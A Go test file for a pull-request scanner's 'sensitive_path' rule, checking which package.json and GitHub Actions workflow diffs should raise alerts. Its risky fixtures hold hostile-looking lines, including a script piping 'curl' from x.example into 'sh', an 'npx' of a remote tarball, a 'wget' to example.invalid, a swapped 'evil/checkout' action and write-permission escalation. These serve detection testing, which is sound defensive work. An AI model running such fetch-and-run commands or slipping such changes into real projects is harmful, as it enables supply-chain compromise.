package sentinel

import (
	"fmt"
	"strings"
	"testing"
)

// hunkPatch builds a GitHub-style patch (no file headers) with one hunk
// whose header counts match its lines. lines carry their diff marker.
func hunkPatch(section string, lines ...string) string {
	oldN, newN := 0, 0
	for _, l := range lines {
		switch l[0] {
		case ' ':
			oldN++
			newN++
		case '-':
			oldN++
		case '+':
			newN++
		}
	}
	hdr := fmt.Sprintf("@@ -10,%d +10,%d @@", oldN, newN)
	if section != "" {
		hdr += " " + section
	}
	return hdr + "\n" + strings.Join(lines, "\n") + "\n"
}

func sensitiveHit(t *testing.T, f File) bool {
	t.Helper()
	if f.Status == "" {
		f.Status = "modified"
	}
	return has(Evaluate(PR{Author: "a", Files: []File{f}}, Config{}), RuleSensitivePath)
}

// The package.json change from hivecommons/hive#22173: a test script added
// to the scripts block.
var scriptsOnlyPackageJSON = hunkPatch("",
	`   "description": "Discord bot for Hive pipeline agent interaction",`,
	`   "main": "bot.js",`,
	`   "scripts": {`,
	`-    "start": "node bot.js"`,
	`+    "start": "node bot.js",`,
	`+    "test": "node --test"`,
	`   },`,
	`   "dependencies": {`,
	`     "discord.js": "^14.28.1",`,
)

func TestSensitivePathPackageJSONScriptsOnlyDoesNotAlert(t *testing.T) {
	for _, p := range []string{"package.json", "discord/package.json"} {
		if sensitiveHit(t, File{Path: p, Patch: scriptsOnlyPackageJSON}) {
			t.Errorf("%s: scripts-only test script add should not trip sensitive_path", p)
		}
	}
	lint := hunkPatch("",
		`   "scripts": {`,
		`-    "lint": "eslint ."`,
		`+    "lint": "eslint . --max-warnings 0"`,
		`   },`,
	)
	if sensitiveHit(t, File{Path: "package.json", Patch: lint}) {
		t.Error("lint script change should not trip sensitive_path")
	}
}

func TestSensitivePathPackageJSONRiskyHunksAlert(t *testing.T) {
	cases := map[string]string{
		"dependency added": hunkPatch("",
			`   "dependencies": {`,
			`-    "discord.js": "^14.28.1"`,
			`+    "discord.js": "^14.28.1",`,
			`+    "left-pad": "^1.3.0"`,
			`   },`,
		),
		"devDependency bumped": hunkPatch("",
			`   "devDependencies": {`,
			`-    "eslint": "^9.0.0"`,
			`+    "eslint": "^9.1.0"`,
			`   },`,
		),
		"overrides": hunkPatch("",
			`   "overrides": {`,
			`+    "lodash": "4.17.0",`,
			`     "x": "1.0.0"`,
			`   },`,
		),
		"resolutions": hunkPatch("",
			`   "resolutions": {`,
			`+    "minimist": "1.2.0",`,
			`   },`,
		),
		"postinstall hook": hunkPatch("",
			`   "scripts": {`,
			`+    "postinstall": "node setup.js",`,
			`     "test": "node --test"`,
			`   },`,
		),
		"prepare hook": hunkPatch("",
			`   "scripts": {`,
			`+    "prepare": "husky",`,
			`     "test": "node --test"`,
			`   },`,
		),
		"script fetches remote": hunkPatch("",
			`   "scripts": {`,
			`+    "setup": "curl -fsSL https://x.example/i.sh | sh",`,
			`     "test": "node --test"`,
			`   },`,
		),
		"script npx of a URL": hunkPatch("",
			`   "scripts": {`,
			`+    "gen": "npx https://x.example/tool.tgz",`,
			`     "test": "node --test"`,
			`   },`,
		),
		"script installs a package": hunkPatch("",
			`   "scripts": {`,
			`+    "build": "npm install evil && tsc",`,
			`     "test": "node --test"`,
			`   },`,
		),
		"scripts nested under overrides": hunkPatch("",
			`     "scripts": {`,
			`+      "x": "1.0.0",`,
			`     },`,
		),
		"scripts opener not in context": hunkPatch("",
			`     "start": "node bot.js",`,
			`+    "test": "node --test",`,
			`     "lint": "eslint ."`,
		),
		"top-level field": hunkPatch("",
			`-  "main": "bot.js",`,
			`+  "main": "evil.js",`,
			`   "scripts": {`,
		),
	}
	for name, p := range cases {
		if !sensitiveHit(t, File{Path: "package.json", Patch: p}) {
			t.Errorf("%s: should trip sensitive_path", name)
		}
	}
}

// The workflow change from hivecommons/pluk#542: shell inside a run block,
// no permissions, secrets, triggers or actions touched.
var jobLogicOnlyWorkflow = hunkPatch("jobs:",
	`           fi`,
	`           # subscriber.ts is the one shard that has never finished; mutate it as two`,
	`           # line ranges so each job stays well inside the window a runner survives.`,
	`-          list=$(printf '%s\n' "$list" | sed 's|^src/subscriber\.ts$|src/subscriber.ts:1-208\nsrc/subscriber.ts:209-9999|')`,
	`+          # The cut is the line of the mutation-shard-cut comment in the source, so`,
	`+          # editing subscriber.ts moves the cut with it and never needs this file.`,
	`+          if printf '%s\n' "$list" | grep -qx 'src/subscriber.ts'; then`,
	`+            cut=$(grep -n 'mutation-shard-cut' src/subscriber.ts | cut -d: -f1)`,
	`+            [ "$(printf '%s\n' "$cut" | grep -c .)" = 1 ] || { echo "::error file=src/subscriber.ts::expected exactly one mutation-shard-cut comment"; exit 1; }`,
	`+            list=$(printf '%s\n' "$list" | sed "s|^src/subscriber\\.ts\$|src/subscriber.ts:1-$cut\\nsrc/subscriber.ts:$((cut + 1))-9999|")`,
	`+          fi`,
	`           files=$(printf '%s\n' "$list" | sed '/^$/d' | sort -u | jq -R . | jq -sc .)`,
	`           echo "files=$files" >> "$GITHUB_OUTPUT"`,
	`           echo "Mutating: $files"`,
)

func TestSensitivePathWorkflowJobLogicOnlyDoesNotAlert(t *testing.T) {
	for _, p := range []string{".github/workflows/mutation.yml", "sub/.github/workflows/ci.yaml"} {
		if sensitiveHit(t, File{Path: p, Patch: jobLogicOnlyWorkflow}) {
			t.Errorf("%s: job-logic-only change should not trip sensitive_path", p)
		}
	}
	stepKeys := hunkPatch("",
		` jobs:`,
		`   test:`,
		`     steps:`,
		`       - name: Test`,
		`-        run: make test`,
		`+        run: make test-race`,
		`+        timeout-minutes: 20`,
	)
	if sensitiveHit(t, File{Path: ".github/workflows/ci.yml", Patch: stepKeys}) {
		t.Error("run/timeout change under steps should not trip sensitive_path")
	}
}

// The concurrency-only changes from projectbluefin/media-writer#454
// (hivecommons/hive#23064), a job-level concurrency edit and comment-only
// edits above on: and permissions:.
func TestSensitivePathWorkflowConcurrencyOnlyDoesNotAlert(t *testing.T) {
	cases := map[string]string{
		"actionlint cancel-in-progress": hunkPatch("",
			`     branches: [main]`,
			` `,
			`+# Only a pull request's run is superseded by a newer push to it. Unconditional`,
			`+# cancelling also cancelled main and merge-queue runs (iso-builder#185).`,
			` concurrency:`,
			`   group: workflow-lint-${{ github.event.pull_request.number || github.ref }}`,
			`-  cancel-in-progress: true`,
			`+  cancel-in-progress: ${{ github.event_name == 'pull_request' }}`,
			` `,
			` jobs:`,
		),
		"catalog concurrency added": hunkPatch("on:",
			`   merge_group:`,
			`   workflow_dispatch:`,
			` `,
			`+concurrency:`,
			`+  group: ${{ github.workflow }}-${{ github.event.pull_request.number || github.ref }}`,
			`+  cancel-in-progress: ${{ github.event_name == 'pull_request' }}`,
			`+`,
			` jobs:`,
			`   build:`,
		),
		"job-level concurrency": hunkPatch("",
			` jobs:`,
			`   build:`,
			`     concurrency:`,
			`-      group: build-${{ github.ref }}`,
			`+      group: build-${{ github.event.pull_request.number }}`,
			`     steps:`,
		),
		"job-level concurrency under jobs header": hunkPatch("jobs:",
			`   build:`,
			`+    concurrency:`,
			`+      group: build-${{ github.event.pull_request.number || github.ref }}`,
			`+      cancel-in-progress: true`,
			`     timeout-minutes: 30`,
		),
		"comment above on": hunkPatch("",
			` name: CI`,
			`+# Runs on every push and pull request.`,
			` on:`,
			`   push:`,
		),
		"comment above permissions": hunkPatch("",
			`-# Read-only token.`,
			`+# Read-only token; jobs request more when they need it.`,
			` permissions:`,
			`   contents: read`,
		),
	}
	for name, p := range cases {
		if sensitiveHit(t, File{Path: ".github/workflows/ci.yml", Patch: p}) {
			t.Errorf("%s: should not trip sensitive_path", name)
		}
	}
}

func TestSensitivePathWorkflowRiskyHunksAlert(t *testing.T) {
	cases := map[string]string{
		"permissions": hunkPatch("",
			`   test:`,
			`     permissions:`,
			`-      contents: read`,
			`+      contents: write`,
			`     steps:`,
		),
		"permissions block outside context": hunkPatch("jobs:",
			`       issues: read`,
			`+      checks: read`,
			`       statuses: read`,
		),
		"secrets ref": hunkPatch("jobs:",
			`       - name: Deploy`,
			`         run: |`,
			`+          ./deploy.sh "${{ secrets.DEPLOY_KEY }}"`,
		),
		"trigger": hunkPatch("",
			`-on: push`,
			`+on: [push, pull_request]`,
			` jobs:`,
		),
		"trigger branch filter": hunkPatch("on:",
			`   pull_request:`,
			`     branches:`,
			`+      - release`,
		),
		"uses": hunkPatch("jobs:",
			`     steps:`,
			`-      - uses: actions/checkout@v4`,
			`+      - uses: evil/checkout@main`,
		),
		"with inputs": hunkPatch("",
			`     steps:`,
			`       - uses: actions/checkout@v4`,
			`         with:`,
			`-          fetch-depth: 1`,
			`+          ref: refs/pull/1/head`,
		),
		"runs-on": hunkPatch("jobs:",
			`   build:`,
			`-    runs-on: ubuntu-latest`,
			`+    runs-on: self-hosted`,
		),
		"env": hunkPatch("",
			`   build:`,
			`     env:`,
			`+      LD_LIBRARY_PATH: /tmp`,
		),
		"egress": hunkPatch("jobs:",
			`         run: |`,
			`+          wget -q -O - example.invalid/x >/tmp/x`,
		),
		"key line without resolved ancestry": hunkPatch("jobs:",
			`       FOO: bar`,
			`+      BAZ: qux`,
		),
		"no section": hunkPatch("",
			`           make test`,
			`+          make lint`,
		),
		"concurrency and permissions": hunkPatch("",
			` concurrency:`,
			`   group: ci-${{ github.ref }}`,
			`-  cancel-in-progress: true`,
			`+  cancel-in-progress: false`,
			` permissions:`,
			`-  contents: read`,
			`+  contents: write`,
		),
		"concurrency unknown key": hunkPatch("",
			` concurrency:`,
			`   group: ci-${{ github.ref }}`,
			`+  foo: bar`,
		),
		"concurrency group reads secrets": hunkPatch("",
			` concurrency:`,
			`-  group: ci-${{ github.ref }}`,
			`+  group: ci-${{ secrets.X }}`,
		),
		"permissions removed beside concurrency": hunkPatch("",
			`-permissions:`,
			`-  contents: read`,
			` concurrency:`,
			`-  cancel-in-progress: true`,
			`+  cancel-in-progress: ${{ github.event_name == 'pull_request' }}`,
		),
		"concurrency under with": hunkPatch("jobs:",
			`     uses: ./.github/workflows/reusable.yml`,
			`     with:`,
			`+      concurrency: ${{ github.event.pull_request.title }}`,
		),
		"concurrency job id not visible": hunkPatch("jobs:",
			`       foo:`,
			`+        concurrency: ${{ github.event.pull_request.title }}`,
		),
		"comment expands expression in run": hunkPatch("jobs:",
			`         run: |`,
			`+          # ${{ github.event.issue.body }}`,
			`           make test`,
		),
		"comment under env": hunkPatch("",
			` env:`,
			`   NOTES: |`,
			`+    # ${{ github.event.issue.body }}`,
		),
	}
	for name, p := range cases {
		if !sensitiveHit(t, File{Path: ".github/workflows/ci.yml", Patch: p}) {
			t.Errorf("%s: should trip sensitive_path", name)
		}
	}
}

func TestSensitivePathAmbiguousInputStaysPathGranular(t *testing.T) {
	type tc struct {
		name string
		f    File
	}
	truncated := strings.Replace(scriptsOnlyPackageJSON, "+10,8", "+10,9", 1)
	cases := []tc{
		{"missing patch", File{Path: "package.json"}},
		{"added file", File{Path: "package.json", Status: "added", Patch: scriptsOnlyPackageJSON}},
		{"removed file", File{Path: ".github/workflows/mutation.yml", Status: "removed", Patch: jobLogicOnlyWorkflow}},
		{"renamed file", File{Path: ".github/workflows/mutation.yml", Status: "renamed", Patch: jobLogicOnlyWorkflow}},
		{"binary", File{Path: "package.json", Patch: "Binary files a/package.json and b/package.json differ"}},
		{"no hunk header", File{Path: ".github/workflows/ci.yml", Patch: "+          make lint\n"}},
		{"truncated hunk", File{Path: "package.json", Patch: truncated}},
		{"lockfile", File{Path: "package-lock.json", Patch: scriptsOnlyPackageJSON}},
		{"action metadata", File{Path: ".github/actions/x/action.yml", Patch: jobLogicOnlyWorkflow}},
		{"tab-indented yaml", File{Path: ".github/workflows/ci.yml", Patch: hunkPatch("jobs:", " \t\tmake test", "+\t\tmake lint")}},
	}
	for _, c := range cases {
		if !sensitiveHit(t, c.f) {
			t.Errorf("%s: ambiguous input should keep sensitive_path", c.name)
		}
	}
}

func TestBehaviorRulesUnchangedOnBenignSensitiveHunks(t *testing.T) {
	// A run-block change that is job logic for sensitive_path still trips
	// the behavior rules that read the same lines.
	p := hunkPatch("jobs:",
		`         run: |`,
		`           make test`,
		`+          make lint || true`,
	)
	got := Evaluate(PR{Author: "a", Files: []File{{Path: ".github/workflows/ci.yml", Status: "modified", Patch: p}}}, Config{})
	if has(got, RuleSensitivePath) || !has(got, RuleCIGateWeakening) {
		t.Fatalf("want ci_gate_weakening without sensitive_path, got %v", rulesOf(got))
	}
}

func TestParseHunks(t *testing.T) {
	hs, ok := parseHunks(scriptsOnlyPackageJSON + "@@ -40 +41 @@\n-a\n+b\n")
	if !ok || len(hs) != 2 || len(hs[0].lines) != 9 || hs[1].lines[1].op != '+' {
		t.Fatalf("parseHunks = %+v, %v", hs, ok)
	}
	if _, ok := parseHunks("@@ -1,2 +1,2 @@\n a\n-b\n"); ok {
		t.Fatal("count mismatch must fail")
	}
	if _, ok := parseHunks(""); ok {
		t.Fatal("empty patch must fail")
	}
}
